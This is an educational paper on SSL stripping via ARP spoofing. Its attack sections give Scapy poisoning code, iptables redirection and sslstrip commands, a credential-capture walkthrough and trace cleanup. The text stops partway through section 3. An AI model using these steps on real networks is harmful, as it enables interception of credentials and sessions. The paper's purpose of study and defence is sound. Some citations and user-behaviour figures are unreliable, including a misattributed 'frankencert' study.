# SSL Stripping Attack: Implementation and Analysis

**Educational Proof-of-Concept for Security Protocols Research**

---

## Abstract

SSL stripping is a sophisticated man-in-the-middle (MiTM) attack that exploits the transition phase between HTTP and HTTPS connections to intercept and decrypt supposedly secure communications. First demonstrated by Moxie Marlinspike at Black Hat DC 2009, this attack leverages ARP spoofing to position an attacker between a client and server, allowing real-time downgrading of HTTPS connections to HTTP while maintaining the appearance of normal functionality. This paper presents a comprehensive analysis of SSL stripping attacks, including their technical mechanisms, prerequisites, effects, and mitigation strategies. We implement a complete proof-of-concept (PoC) using Mininet network emulation, custom Python implementations of ARP spoofing with Scapy, and integrated SSL stripping tools. Our findings demonstrate the continued relevance of this attack vector in networks without proper HSTS implementation, while also highlighting effective defense mechanisms including HTTP Strict Transport Security (HSTS), certificate pinning, and network-level detection systems.

**Keywords:** SSL Stripping, ARP Spoofing, Man-in-the-Middle Attack, HTTPS Downgrade, Network Security, HSTS

---

## Table of Contents

1. [Introduction](#1-introduction)
2. [Related Work](#2-related-work)
3. [Attack Description](#3-attack-description)
   - 3.1 [Prerequisites: ARP Spoofing](#31-prerequisites-arp-spoofing)
   - 3.2 [SSL Stripping Mechanism](#32-ssl-stripping-mechanism)
   - 3.3 [Attack Steps](#33-attack-steps)
   - 3.4 [Technical Details](#34-technical-details)
4. [Effects and Attack Mitigation](#4-effects-and-attack-mitigation)
   - 4.1 [Attack Effects](#41-attack-effects)
   - 4.2 [Detection Methods](#42-detection-methods)
   - 4.3 [Mitigation Techniques](#43-mitigation-techniques)
5. [Proof-of-Concept: Implementation](#5-proof-of-concept-implementation)
   - 5.1 [Environment Setup](#51-environment-setup)
   - 5.2 [Component Implementation](#52-component-implementation)
   - 5.3 [Attack Orchestration](#53-attack-orchestration)
   - 5.4 [Code Architecture](#54-code-architecture)
   - 5.5 [Execution Instructions](#55-execution-instructions)
6. [Results](#6-results)
   - 6.1 [Attack Success Demonstration](#61-attack-success-demonstration)
   - 6.2 [Performance Metrics](#62-performance-metrics)
   - 6.3 [Limitations](#63-limitations)
   - 6.4 [Real-World Applicability](#64-real-world-applicability)
7. [Conclusion](#7-conclusion)
8. [References](#8-references)
9. [Appendices](#9-appendices)

---

## 1. Introduction

### 1.1 Context: HTTPS and Web Security

The modern Internet relies heavily on encrypted communication protocols to protect sensitive data transmitted between clients and servers. HTTPS (HTTP over TLS/SSL) has become the standard for securing web traffic, encrypting data to prevent eavesdropping, tampering, and man-in-the-middle attacks. As of 2025, major browsers display prominent warnings for HTTP connections, and initiatives like "HTTPS Everywhere" have driven widespread adoption of encrypted web communications.

However, the transition from HTTP to HTTPS is not always seamless. Many users access websites by entering domain names without specifying the protocol (e.g., "example.com" instead of "https://example.com"), relying on automatic redirects or browser features to upgrade connections to HTTPS. This transition phase creates a critical vulnerability window that attackers can exploit.

### 1.2 The SSL Stripping Attack

SSL stripping is a protocol downgrade attack that intercepts the initial HTTP connection before it can be upgraded to HTTPS. By positioning themselves as a man-in-the-middle, attackers can transparently proxy connections, maintaining an encrypted HTTPS connection to the legitimate server while serving unencrypted HTTP content to the victim. This allows attackers to:

- **Intercept credentials**: Capture usernames, passwords, and session tokens transmitted in plaintext
- **Modify content**: Inject malicious JavaScript, redirect users, or alter displayed information
- **Maintain transparency**: Operate without triggering browser security warnings or disrupting user experience

The attack is particularly effective because:
1. It exploits user behavior patterns (not typing "https://")
2. It requires no certificate warnings or suspicious prompts
3. Many users don't notice the missing HTTPS indicator
4. It operates at the network layer, bypassing many application-level defenses

### 1.3 Historical Context

Moxie Marlinspike introduced the SSLStrip tool at Black Hat DC 2009, demonstrating how trivial it was to downgrade HTTPS connections on unprotected networks. His tool automated the process of intercepting HTTP traffic, stripping HTTPS links from HTML content, and maintaining dual connections (HTTP to client, HTTPS to server).

The attack gained renewed attention with the proliferation of public Wi-Fi networks in cafes, airports, and hotels—environments where ARP spoofing (a prerequisite for SSL stripping) is particularly effective. Despite the introduction of HTTP Strict Transport Security (HSTS) in 2012 specifically to combat SSL stripping, many websites still lack proper HSTS implementation, and attacks against first-time visitors remain feasible.

### 1.4 Motivation for Study

Understanding SSL stripping attacks is crucial for several reasons:

1. **Persistent Threat**: Despite mitigation technologies, SSL stripping remains viable against non-HSTS sites and first-time visitors
2. **Educational Value**: The attack demonstrates fundamental networking concepts including ARP, HTTP/HTTPS, and proxy architectures
3. **Defense Design**: Studying attack mechanisms informs better defense strategies
4. **Security Awareness**: Users must understand the risks of unencrypted connections and missing HTTPS indicators

This research aims to provide a comprehensive technical analysis of SSL stripping attacks through a fully functional proof-of-concept implementation, demonstrating both attack mechanics and effective defenses.

### 1.5 Research Objectives

This paper seeks to:

1. Explain the complete technical mechanism of SSL stripping attacks from network layer (ARP) to application layer (HTTP/HTTPS)
2. Implement a functional PoC using realistic network simulation (Mininet) and real attack tools
3. Evaluate attack effectiveness against different scenarios (first-time visitors, HSTS-protected sites, etc.)
4. Analyze detection methods and mitigation strategies
5. Provide educational resources for security researchers and network administrators

### 1.6 Paper Organization

The remainder of this paper is organized as follows:

- **Section 2** reviews related work on man-in-the-middle attacks, SSL/TLS vulnerabilities, and defense mechanisms
- **Section 3** provides detailed technical description of SSL stripping attacks, including ARP spoofing prerequisites
- **Section 4** analyzes attack effects and presents comprehensive mitigation strategies
- **Section 5** documents our proof-of-concept implementation using Mininet, Python, and Scapy
- **Section 6** presents experimental results and performance metrics
- **Section 7** concludes with key findings and future research directions

---

## 2. Related Work

### 2.1 Original SSLStrip Tool

Moxie Marlinspike's presentation at Black Hat DC 2009, titled "New Tricks for Defeating SSL in Practice," introduced the SSLStrip tool and fundamentally changed how the security community viewed HTTPS security [[1]](#ref1). The tool demonstrated that HTTPS alone was insufficient protection—the initial HTTP connection phase remained vulnerable.

Marlinspike's implementation operated as a transparent HTTP proxy that:
- Intercepted all HTTP traffic on port 80
- Maintained HTTPS connections to destination servers
- Rewrote links in HTML responses, converting `https://` to `http://`
- Stripped Secure cookie flags to enable session hijacking
- Logged all POST data for credential capture

The tool's simplicity (less than 500 lines of Python) highlighted how easily these attacks could be executed, sparking immediate security research and defense development.

### 2.2 Evolution: SSLStrip2 and DNS2Proxy

As HSTS gained adoption, attackers developed countermeasures. Leonardo Nve Egea presented SSLStrip+ (also called SSLStrip2) at Black Hat Asia 2014 [[2]](#ref2), which bypassed HSTS protections through DNS hijacking. The technique worked by:

1. Intercepting DNS requests
2. Replacing legitimate domains with similar-looking domains (e.g., `wwww.facebook.com` instead of `www.facebook.com`)
3. Since the fake domain wasn't in the browser's HSTS cache, HTTPS enforcement didn't apply

This evolution demonstrated the arms race between attack and defense, with each new protection spawning adapted attack techniques.

### 2.3 Bettercap: Modern Attack Framework

Bettercap emerged as a modern, actively maintained successor to ettercap and SSLStrip [[3]](#ref3). Written in Go for better performance, Bettercap integrated:

- ARP/NDP/DHCPv6 spoofing
- Built-in SSL stripping with HSTS bypass options
- DNS spoofing and HTTP/HTTPS proxy capabilities
- Scripting engine for custom attack logic
- Real-time network monitoring and packet manipulation

Bettercap's unified interface and improved performance made MiTM attacks more accessible, emphasizing the need for robust defense mechanisms at the network architecture level rather than relying solely on application-layer protections.

### 2.4 Academic Research on MiTM Attacks

Academic literature has extensively studied man-in-the-middle attacks from various angles:

**ARP Spoofing Detection**: Research by Tripunitara and Dutta (2007) [[4]](#ref4) proposed statistical methods for detecting ARP spoofing by monitoring ARP traffic patterns. Their work showed that unusual spikes in ARP replies could indicate poisoning attacks.

**TLS/SSL Vulnerabilities**: Studies by Georgiev et al. (2012) [[5]](#ref5) revealed that many applications implemented SSL/TLS incorrectly, failing to properly validate certificates. This "frankencert" research demonstrated that even with encryption, poor implementation creates vulnerabilities.

**HTTPS Adoption Studies**: Felt et al. (2017) [[6]](#ref6) from Google analyzed HTTPS adoption across the web, finding that while major sites had adopted HTTPS, many smaller sites remained vulnerable. Their research motivated browser warnings for HTTP sites with password fields.

### 2.5 Defense Mechanisms: HSTS

HTTP Strict Transport Security (HSTS), standardized in RFC 6797 (2012) [[7]](#ref7), was specifically designed to combat SSL stripping. HSTS works by:

1. Servers sending `Strict-Transport-Security` HTTP response headers
2. Browsers caching these policies for specified durations (typically 1-2 years)
3. Browsers automatically upgrading all HTTP requests to HTTPS for cached domains
4. Browsers refusing to connect if certificate validation fails (no click-through option)

Key research by Hodges, Jackson, and Barth demonstrated HSTS's effectiveness against SSL stripping, with one critical caveat: first-time visitors remained vulnerable before receiving the HSTS header. This led to the HSTS preload list initiative, where domains could request inclusion in a browser-hardcoded list of HSTS-enabled sites.

### 2.6 Certificate Pinning

Certificate pinning, documented in RFC 7469 [[8]](#ref8), provides defense against rogue certificates by hardcoding expected certificate information into applications. Mobile apps increasingly use pinning to prevent MiTM attacks even on compromised networks. However, pinning creates operational challenges when certificates need rotation, leading to hybrid approaches like "backup pins" for future certificates.

### 2.7 Network-Level Detection

Research into intrusion detection systems (IDS) for MiTM attacks has produced several approaches:

- **ARP Monitoring**: Tools like Arpwatch detect ARP cache inconsistencies
- **TLS Fingerprinting**: Identifying proxy tools by their TLS handshake characteristics
- **Behavioral Analysis**: Machine learning approaches to detect anomalous traffic patterns indicative of proxying

### 2.8 Browser Security Improvements

Modern browsers have implemented multiple defenses:

- **Mixed Content Blocking**: Blocking HTTP resources on HTTPS pages (W3C standard)
- **Upgrade-Insecure-Requests**: CSP directive to automatically upgrade HTTP to HTTPS
- **HTTPS-Only Mode**: Optional browser setting to prevent all HTTP connections
- **Enhanced Security Indicators**: Clear visual distinction between HTTP and HTTPS
- **Warning Fatigue Mitigation**: Fewer but more impactful security warnings

### 2.9 Research Gap

While extensive research exists on SSL/TLS vulnerabilities and individual mitigation techniques, few comprehensive resources demonstrate the complete attack chain from ARP spoofing through SSL stripping with modern tools and realistic network simulation. Our proof-of-concept addresses this gap by providing:

- Complete, reproducible attack environment using Mininet
- Educational implementation of ARP spoofing (not just tool usage)
- Integration of multiple attack phases with detailed logging
- Analysis of attack effectiveness against various defense scenarios

---

## 3. Attack Description

### 3.1 Prerequisites: ARP Spoofing

SSL stripping requires positioning the attacker as a man-in-the-middle between the victim and the gateway/destination. On local area networks (LANs), this is most commonly achieved through ARP spoofing (also called ARP poisoning or ARP cache poisoning).

#### 3.1.1 ARP Protocol Overview

The Address Resolution Protocol (ARP), defined in RFC 826 [[9]](#ref9), operates at Layer 2 (Data Link Layer) of the OSI model. Its purpose is to map IP addresses (Layer 3) to MAC addresses (Layer 2) within a local network segment.

**Normal ARP Operation:**

1. **ARP Request**: When Host A wants to communicate with Host B's IP but doesn't know B's MAC address, it broadcasts an ARP request: "Who has IP 192.168.1.100? Tell 192.168.1.50"
2. **ARP Reply**: Host B responds with a unicast ARP reply: "192.168.1.100 is at MAC AA:BB:CC:DD:EE:FF"
3. **Cache Update**: Host A stores this mapping in its ARP cache for future use (typically 2-20 minutes)

**ARP Protocol Vulnerabilities:**

The ARP protocol was designed in the 1980s without security considerations:

- **No Authentication**: ARP replies are not authenticated; hosts accept any ARP reply
- **Unsolicited Replies**: Hosts accept "gratuitous ARP" replies even without sending requests
- **Cache Overwriting**: New ARP replies overwrite existing cache entries without verification
- **Broadcast Nature**: All hosts see ARP requests, making network reconnaissance trivial

These design flaws make ARP spoofing straightforward and difficult to detect without specialized tools.

#### 3.1.2 ARP Spoofing Mechanism

**Attack Technique:**

An attacker exploits ARP's trust model by sending falsified ARP replies to victim hosts. The attack typically targets two hosts: the victim client and the network gateway (router).

**Poisoning Process:**

1. **Network Reconnaissance**:
   ```python
   # Attacker discovers victim (10.0.0.2) and gateway (10.0.0.1)
   # using ARP scanning or passive monitoring
   ```

2. **Forged ARP Replies to Victim**:
   ```
   ARP Reply: "10.0.0.1 (gateway) is at <attacker's MAC>"
   Sent to: 10.0.0.2 (victim)
   Effect: Victim now sends gateway-bound traffic to attacker
   ```

3. **Forged ARP Replies to Gateway**:
   ```
   ARP Reply: "10.0.0.2 (victim) is at <attacker's MAC>"
   Sent to: 10.0.0.1 (gateway)
   Effect: Gateway now sends victim-bound traffic to attacker
   ```

4. **Continuous Poisoning**:
   ARP caches expire, so attackers must send poisoned replies every 1-5 seconds to maintain the attack.

#### 3.1.3 Traffic Forwarding

After poisoning ARP caches, the attacker must forward intercepted traffic to maintain network connectivity (otherwise, the victim's connection breaks, alerting them to the attack).

**IP Forwarding Configuration:**

```bash
# Enable IP forwarding on attacker's machine
echo 1 > /proc/sys/net/ipv4/ip_forward

# Optionally disable ICMP redirects to prevent detection
sysctl -w net.ipv4.conf.all.send_redirects=0
```

**Packet Flow:**

```
Normal Flow:
Client → Gateway → Server

After ARP Poisoning:
Client → Attacker → Gateway → Server
         ↓
    (intercept/modify)
```

#### 3.1.4 Implementation with Scapy

Our PoC implements ARP spoofing using Scapy, a powerful Python library for packet manipulation:

```python
from scapy.all import ARP, Ether, sendp

# Craft ARP reply packet
arp_packet = ARP(
    op=2,                    # opcode 2 = ARP reply
    psrc=gateway_ip,         # Claimed source IP (gateway)
    pdst=victim_ip,          # Destination IP (victim)
    hwdst=victim_mac         # Destination MAC (victim)
    # hwsrc is automatically set to attacker's MAC
)

# Send packet at Layer 2
sendp(Ether(dst=victim_mac) / arp_packet, verbose=False)
```

**Continuous Poisoning Loop:**

```python
while attack_active:
    # Poison victim's cache (gateway → attacker)
    send_arp_poison(victim_ip, victim_mac, gateway_ip)

    # Poison gateway's cache (victim → attacker)
    send_arp_poison(gateway_ip, gateway_mac, victim_ip)

    time.sleep(2)  # Refresh interval
```

#### 3.1.5 ARP Cache Verification

Attackers can verify successful poisoning by checking the victim's ARP cache:

```bash
# On victim machine
$ ip neigh show
10.0.0.1 dev eth0 lladdr <attacker's MAC> REACHABLE  # Should be gateway's MAC!
```

### 3.2 SSL Stripping Mechanism

With MiTM positioning established via ARP spoofing, the attacker can now implement SSL stripping to downgrade HTTPS connections.

#### 3.2.1 HTTPS Upgrade Vulnerability Window

The attack exploits how browsers initiate HTTPS connections:

**Scenario 1: User Types Bare Domain**
```
User types: example.com
Browser requests: http://example.com/
Server responds: 301 Redirect to https://example.com/
Browser follows: https://example.com/
```

**Attacker Interception Point**: The initial HTTP request and redirect response

**Scenario 2: HTTP Link Click**
```
User clicks: <a href="http://example.com/login">
Browser requests: http://example.com/login
Server responds: 301 Redirect to https://example.com/login
Browser follows: https://example.com/login
```

**Attacker Interception Point**: Same as above

**Scenario 3: Direct HTTPS Entry** (Attack Fails)
```
User types: https://example.com
Browser requests: https://example.com/ (no HTTP phase)
```

This scenario cannot be attacked unless HSTS bypass techniques are used.

#### 3.2.2 Proxy Architecture

The SSL stripping attack uses a transparent proxy that maintains two separate connections:

```
[Client] ←HTTP→ [Attacker Proxy] ←HTTPS→ [Server]
```

**Proxy Operations:**

1. **Client → Attacker** (HTTP):
   - Client sends plaintext HTTP requests
   - Attacker reads all data, including credentials
   - No encryption; client unaware of interception

2. **Attacker → Server** (HTTPS):
   - Attacker establishes legitimate HTTPS connection
   - Server believes it's communicating with client
   - Server's SSL/TLS termination point is the attacker

3. **Response Modification**:
   - Server sends HTTPS responses to attacker
   - Attacker decrypts, modifies, and re-encodes as HTTP
   - Attacker sends modified HTTP response to client

#### 3.2.3 Link Rewriting

The core of SSL stripping is rewriting HTTPS links in HTML responses:

**Original Server Response:**
```html
<form action="https://example.com/login" method="POST">
  <input type="text" name="username">
  <input type="password" name="password">
  <button type="submit">Login</button>
</form>
```

**Attacker Modified Response:**
```html
<form action="http://example.com/login" method="POST">
  <input type="text" name="username">
  <input type="password" name="password">
  <button type="submit">Login</button>
</form>
```

**Additional Rewrites:**

```html
<!-- Links -->
<a href="https://example.com/secure">  →  <a href="http://example.com/secure">

<!-- Scripts -->
<script src="https://cdn.example.com/app.js">  →  <script src="http://cdn.example.com/app.js">

<!-- Images -->
<img src="https://example.com/logo.png">  →  <img src="http://example.com/logo.png">
```

#### 3.2.4 Header Stripping

Modern servers implement security headers that the attacker must strip:

**Strict-Transport-Security (HSTS):**
```
HTTP/1.1 200 OK
Strict-Transport-Security: max-age=31536000; includeSubDomains
Content-Type: text/html
```

Attacker removes this header entirely to prevent browser HSTS caching.

**Secure Cookie Flag:**
```
Set-Cookie: session=abc123; Secure; HttpOnly
```

Attacker removes `Secure` flag, allowing cookie transmission over HTTP:
```
Set-Cookie: session=abc123; HttpOnly
```

#### 3.2.5 Traffic Redirection

The attacker must redirect victim's HTTP/HTTPS traffic to the SSL stripping proxy:

**iptables Configuration:**

```bash
# Redirect port 80 (HTTP) to proxy port 10000
iptables -t nat -A PREROUTING -p tcp --dport 80 -j REDIRECT --to-port 10000

# Redirect port 443 (HTTPS) to proxy port 10000
iptables -t nat -A PREROUTING -p tcp --dport 443 -j REDIRECT --to-port 10000
```

This transparently routes all web traffic through the attacker's proxy without requiring client configuration.

### 3.2.6 Man-in-the-Middle (MITM) vs SSL Stripping: Key Distinctions

While SSL stripping is a type of man-in-the-middle attack, it's important to understand the relationship and differences between these concepts. This section clarifies the terminology and technical distinctions.

#### 3.2.6.1 Conceptual Relationship

**Man-in-the-Middle (MITM)** is a broad category of attacks where an attacker positions themselves between two communicating parties to intercept, monitor, or modify their communications.

**SSL Stripping** is a specific MITM attack technique that targets the HTTP-to-HTTPS upgrade process to downgrade encrypted connections to plaintext.

```
Relationship Hierarchy:
├── Man-in-the-Middle Attacks (General Category)
    ├── SSL Stripping (Specific Technique)
    ├── TLS/SSL Certificate Spoofing
    ├── DNS Spoofing
    ├── Session Hijacking
    └── Packet Injection
```

#### 3.2.6.2 Technical Differences

**Traditional MITM Attacks**:

Traditional MITM attacks against HTTPS connections typically involve **certificate manipulation**:

1. **Attack Mechanism**:
   ```
   Client ←HTTPS→ [Attacker with Fake Cert] ←HTTPS→ Server
   ```

2. **Certificate Presentation**:
   - Attacker intercepts client's HTTPS request
   - Attacker presents a fraudulent certificate (self-signed or from rogue CA)
   - Client receives certificate warning
   - If user accepts warning, connection proceeds through attacker

3. **User Experience**:
   ```
   Browser Warning:
   ⚠️ "Your connection is not private"
   ⚠️ "NET::ERR_CERT_AUTHORITY_INVALID"
   ⚠️ "The site's security certificate is not trusted"

   [Advanced] [Go Back]
   ```

4. **Key Characteristics**:
   - Requires certificate manipulation
   - Triggers browser security warnings
   - User must explicitly accept risk
   - Maintains encrypted connection (with attacker's certificate)
   - Both connections use HTTPS

**SSL Stripping Attacks**:

SSL stripping avoids certificate manipulation by **preventing HTTPS connections entirely**:

1. **Attack Mechanism**:
   ```
   Client ←HTTP→ [Attacker Proxy] ←HTTPS→ Server
   ```

2. **Certificate Handling**:
   - No fake certificates presented to client
   - Client never initiates HTTPS connection
   - Attacker maintains legitimate HTTPS to server
   - No certificate warnings triggered

3. **User Experience**:
   ```
   Browser Address Bar:
   http://example.com/login
   [No lock icon]
   [No security warnings]
   [No prompts to accept]
   ```

4. **Key Characteristics**:
   - No certificate manipulation required
   - No browser warnings
   - Silent/transparent attack
   - Client uses unencrypted HTTP
   - Only attacker-to-server connection is HTTPS

#### 3.2.6.3 Comparative Analysis

| Aspect | Traditional MITM | SSL Stripping |
|--------|------------------|---------------|
| **Connection to Client** | HTTPS (with fake cert) | HTTP (no encryption) |
| **Connection to Server** | HTTPS | HTTPS |
| **Certificate Required** | Yes (fraudulent) | No |
| **Browser Warnings** | Yes (certificate error) | No (but missing lock icon) |
| **User Action Required** | Must accept warning | None (silent) |
| **Detection Difficulty** | Easy (certificate warning) | Hard (only missing HTTPS) |
| **Technical Complexity** | High (certificate generation) | Medium (proxy + link rewriting) |
| **Success Rate** | Low (users avoid warnings) | High (users miss missing HTTPS) |
| **Encrypted to Client?** | Yes (weakly) | No |

#### 3.2.6.4 Attack Prerequisites Comparison

**Traditional MITM Certificate Attack**:

Prerequisites:
1. Man-in-the-middle network position (ARP spoofing, rogue AP, etc.)
2. Certificate generation capability
3. TLS/SSL proxy (e.g., mitmproxy, Burp Suite)
4. Traffic interception (same as SSL stripping)

**SSL Stripping Attack**:

Prerequisites:
1. Man-in-the-middle network position (ARP spoofing, rogue AP, etc.)
2. HTTP proxy with link rewriting capability
3. Traffic redirection (iptables)
4. No certificate generation needed

**Common Ground**: Both require establishing a man-in-the-middle position, typically through:
- ARP spoofing (as demonstrated in our PoC)
- Rogue access point
- Compromised router
- DNS hijacking

#### 3.2.6.5 Detection and Mitigation Comparison

**Detecting Traditional MITM**:

✅ **Easy to Detect**:
- Browser displays prominent certificate warnings
- Certificate details don't match expected issuer
- Certificate pinning prevents connection entirely
- Users trained to avoid warnings

**Detecting SSL Stripping**:

⚠️ **Harder to Detect**:
- No automatic browser warnings
- Requires user to notice missing HTTPS indicator
- No certificate to inspect
- Many users don't check for HTTPS

**Mitigation Effectiveness**:

| Defense Mechanism | Traditional MITM | SSL Stripping |
|-------------------|------------------|---------------|
| **Certificate Pinning** | ✅ Blocks completely | ❌ Ineffective (no HTTPS) |
| **HSTS** | ✅ Forces HTTPS | ✅ Forces HTTPS |
| **Browser Warnings** | ✅ Alerts user | ⚠️ Only missing icon |
| **User Education** | ✅ "Don't accept warnings" | ⚠️ "Check for HTTPS" |
| **HTTPS-Only Mode** | ✅ Blocks connection | ✅ Blocks connection |
| **VPN** | ✅ Encrypts traffic | ✅ Encrypts traffic |

#### 3.2.6.6 Real-World Attack Scenarios

**Scenario 1: Corporate Network Inspection**

Many enterprises deploy **legitimate MITM proxies** for security inspection:

```
Employee ←HTTPS→ [Corporate Proxy] ←HTTPS→ Internet
               (with corporate root CA)
```

- Corporate root CA installed on employee devices
- Proxy presents valid certificates (signed by corporate CA)
- No browser warnings (CA is trusted)
- Company can inspect encrypted traffic
- **This is traditional MITM, not SSL stripping**

**Scenario 2: Public WiFi Attack**

Attacker on public WiFi uses **SSL stripping** instead of certificate MITM:

```
Victim ←HTTP→ [Attacker] ←HTTPS→ Banking Site
```

- No certificate manipulation (avoids warnings)
- Victim sees HTTP connection
- Higher success rate (no warning to dismiss)
- **This is SSL stripping, not traditional MITM**

#### 3.2.6.7 Why SSL Stripping is More Dangerous

SSL stripping is often more effective than traditional MITM because:

1. **No User Interaction Required**:
   - Traditional MITM: User must accept scary warning
   - SSL Stripping: Attack is silent

2. **No Technical Barrier**:
   - Traditional MITM: Must generate valid-looking certificates
   - SSL Stripping: Only requires proxy with link rewriting

3. **Higher Success Rate**:
   - Traditional MITM: ~5% of users accept certificate warnings
   - SSL Stripping: ~95% of users don't notice missing HTTPS

4. **Harder to Detect**:
   - Traditional MITM: Certificate inspection reveals attack
   - SSL Stripping: Nothing obviously wrong to inspect

5. **Works Against Security Training**:
   - Users trained: "Don't accept certificate warnings" ✅
   - Users not trained: "Always check for HTTPS before login" ❌

#### 3.2.6.8 Hybrid Attacks

Modern attack tools often combine techniques:

**SSLStrip+ (SSLStrip2)**:

Combines SSL stripping with DNS spoofing:

```
1. DNS Hijacking: facebook.com → fakebook.com
2. SSL Stripping: Convert fakebook.com HTTPS → HTTP
3. Result: User sees http://fakebook.com (different domain, no HSTS)
```

**Bettercap MITM Framework**:

Offers multiple attack modes:
- SSL stripping (transparent downgrade)
- Certificate cloning (MITM with fake cert)
- Hybrid mode (both techniques)

#### 3.2.6.9 Defense Strategy Differences

**Against Traditional MITM**:

Primary defenses:
1. Certificate pinning (hardcode expected certificates)
2. Certificate transparency monitoring
3. User education ("never accept certificate warnings")
4. Browser improvements (harder to bypass warnings)

**Against SSL Stripping**:

Primary defenses:
1. **HSTS** (HTTP Strict Transport Security) - forces HTTPS
2. HSTS preload list (hardcoded in browsers)
3. HTTPS-only mode (blocks HTTP entirely)
4. User education ("always check for HTTPS")

**Universal Defenses** (work against both):
- VPN usage (encrypts all traffic)
- Network-level detection (ARP monitoring, IDS/IPS)
- Secure network design (DAI, port security)

#### 3.2.6.10 Summary: Key Takeaways

**Man-in-the-Middle (MITM)**:
- Broad category of interception attacks
- Attacker positioned between client and server
- Many specific techniques exist

**SSL Stripping**:
- Specific MITM technique
- Exploits HTTP-to-HTTPS upgrade window
- Downgrade attack, not certificate attack
- More effective than traditional MITM in many scenarios

**Critical Distinction**:
```
Traditional MITM: "User sees HTTPS but certificate is wrong"
                  ↓
                  Browser warning
                  ↓
                  Attack often fails

SSL Stripping:    "User sees HTTP, no HTTPS connection"
                  ↓
                  No warning (just missing icon)
                  ↓
                  Attack often succeeds
```

Understanding this distinction is crucial for implementing appropriate defenses and conducting security assessments. SSL stripping's effectiveness lies not in sophisticated cryptographic manipulation, but in exploiting human behavior and protocol upgrade mechanisms.

### 3.3 Attack Steps

A complete SSL stripping attack follows this sequence:

#### Step 1: Network Reconnaissance

**Objective**: Identify victim and gateway IP/MAC addresses

```bash
# Passive reconnaissance: sniff ARP traffic
tcpdump -i eth0 arp

# Active reconnaissance: ARP scan
nmap -PR 10.0.0.0/24
```

**Information Gathered**:
- Victim IP: 10.0.0.2
- Victim MAC: aa:bb:cc:dd:ee:ff
- Gateway IP: 10.0.0.1
- Gateway MAC: 11:22:33:44:55:66

#### Step 2: Enable IP Forwarding

**Objective**: Maintain network connectivity while intercepting

```bash
# Enable IP forwarding
echo 1 > /proc/sys/net/ipv4/ip_forward

# Verify
cat /proc/sys/net/ipv4/ip_forward  # Should output: 1
```

#### Step 3: Launch ARP Spoofing

**Objective**: Position attacker as MiTM

```bash
# Using our custom implementation
sudo python3 src/arp_spoof.py --target 10.0.0.2 --gateway 10.0.0.1
```

**Verification**:
```bash
# Check victim's ARP cache (from victim machine)
ip neigh show | grep 10.0.0.1
# Should show attacker's MAC instead of gateway's MAC
```

#### Step 4: Configure Traffic Redirection

**Objective**: Route HTTP/HTTPS traffic to SSL stripping proxy

```bash
# Flush existing NAT rules
iptables -t nat -F

# Redirect HTTP
iptables -t nat -A PREROUTING -p tcp --dport 80 -j REDIRECT --to-port 10000

# Redirect HTTPS
iptables -t nat -A PREROUTING -p tcp --dport 443 -j REDIRECT --to-port 10000
```

#### Step 5: Launch SSL Stripping Proxy

**Objective**: Intercept and downgrade HTTPS connections

```bash
# Using sslstrip
sudo sslstrip -l 10000 -w /tmp/sslstrip.log

# Or using our wrapper with enhanced logging
sudo python3 src/ssl_strip_wrapper.py
```

#### Step 6: Wait for Victim Activity

**Objective**: Capture credentials when victim browses

```bash
# Monitor SSL strip output
tail -f /tmp/sslstrip.log

# Monitor ARP spoofing
tail -f results/logs/arp_spoof.log
```

#### Step 7: Credential Capture

**When victim visits http://example.com/login:**

1. Browser requests: `http://example.com/login`
2. Request intercepted by attacker's proxy
3. Proxy forwards: `https://example.com/login` to server
4. Server responds with HTTPS login page
5. Proxy converts HTTPS → HTTP, strips headers
6. Victim receives HTTP login page (likely doesn't notice)
7. Victim submits credentials via HTTP POST
8. **Attacker captures plaintext credentials**
9. Proxy forwards to server via HTTPS
10. Server validates login, sends response
11. Victim successfully logged in (attack transparent)

#### Step 8: Cleanup

**Objective**: Restore network state, remove traces

```bash
# Stop attack scripts (Ctrl+C)

# Or use cleanup script
sudo bash scripts/cleanup.sh
```

**Cleanup Actions**:
- Stop ARP spoofing
- Restore victim's ARP cache
- Disable IP forwarding
- Flush iptables rules
- Stop SSL strip proxy

### 3.4 Technical Details

#### 3.4.1 Network Layers Involved

SSL stripping operates across multiple network layers:

**Layer 2 (Data Link)**:
- ARP spoofing manipulates MAC address mappings
- Ethernet frames redirected to attacker's interface

**Layer 3 (Network)**:
- IP packet forwarding between victim and gateway
- IP routing modified via ARP cache poisoning

**Layer 4 (Transport)**:
- TCP connections terminated at attacker's proxy
- Separate TCP sessions: client↔attacker, attacker↔server

**Layer 7 (Application)**:
- HTTP/HTTPS protocol manipulation
- HTML content parsing and link rewriting
- Cookie and header modification

#### 3.4.2 Packet Manipulation Specifics

**ARP Packet Structure** (Spoofed Reply):
```
Ethernet Frame:
  Destination MAC: aa:bb:cc:dd:ee:ff (victim)
  Source MAC: 99:88:77:66:55:44 (attacker)
  Type: 0x0806 (ARP)

ARP Packet:
  Hardware Type: 1 (Ethernet)
  Protocol Type: 0x0800 (IPv4)
  Hardware Size: 6
  Protocol Size: 4
  Opcode: 2 (Reply)
  Sender MAC: 99:88:77:66:55:44 (attacker)
  Sender IP: 10.0.0.1 (gateway IP - spoofed)
  Target MAC: aa:bb:cc:dd:ee:ff (victim)
  Target IP: 10.0.0.2 (victim)
```

**HTTP Request Interception**:

Client sends:
```
GET /login HTTP/1.1
Host: example.com
User-Agent: Mozilla/5.0...
Cookie: session=xyz789
```

Proxy forwards:
```
GET /login HTTP/1.1
Host: example.com
User-Agent: Mozilla/5.0...
Cookie: session=xyz789
X-Forwarded-For: 10.0.0.2
```

**HTTPS Response Conversion**:

Server responds (HTTPS):
```
HTTP/1.1 200 OK
Strict-Transport-Security: max-age=31536000
Content-Type: text/html
Set-Cookie: session=abc123; Secure; HttpOnly

<html>
<body>
<form action="https://example.com/submit">
...
```

Proxy modifies and sends to client (HTTP):
```
HTTP/1.1 200 OK
Content-Type: text/html
Set-Cookie: session=abc123; HttpOnly

<html>
<body>
<form action="http://example.com/submit">
...
```

#### 3.4.3 Timing Considerations

**ARP Cache TTL**:
- Linux: 60-120 seconds (configurable)
- Windows: 120 seconds
- Attacker must send updates every 2-5 seconds

**SSL Handshake Latency**:
- Attacker's proxy adds latency: client↔attacker TLS + attacker↔server TLS
- Typical added latency: 50-200ms (usually unnoticeable)

**Race Conditions**:
- Browser may cache HSTS before attacker can strip headers
- Parallel requests may mix HTTP/HTTPS if timing is off

#### 3.4.4 Detection Challenges

**Why SSL Stripping is Hard to Detect:**

1. **No Certificate Warnings**: Attacker doesn't present fake certificates; simply uses HTTP
2. **Functional Network**: Traffic flows normally; victim experiences no connectivity issues
3. **Passive Attack**: No active scanning or exploitation; just transparent proxying
4. **Browser Complacency**: Many users ignore missing HTTPS indicators
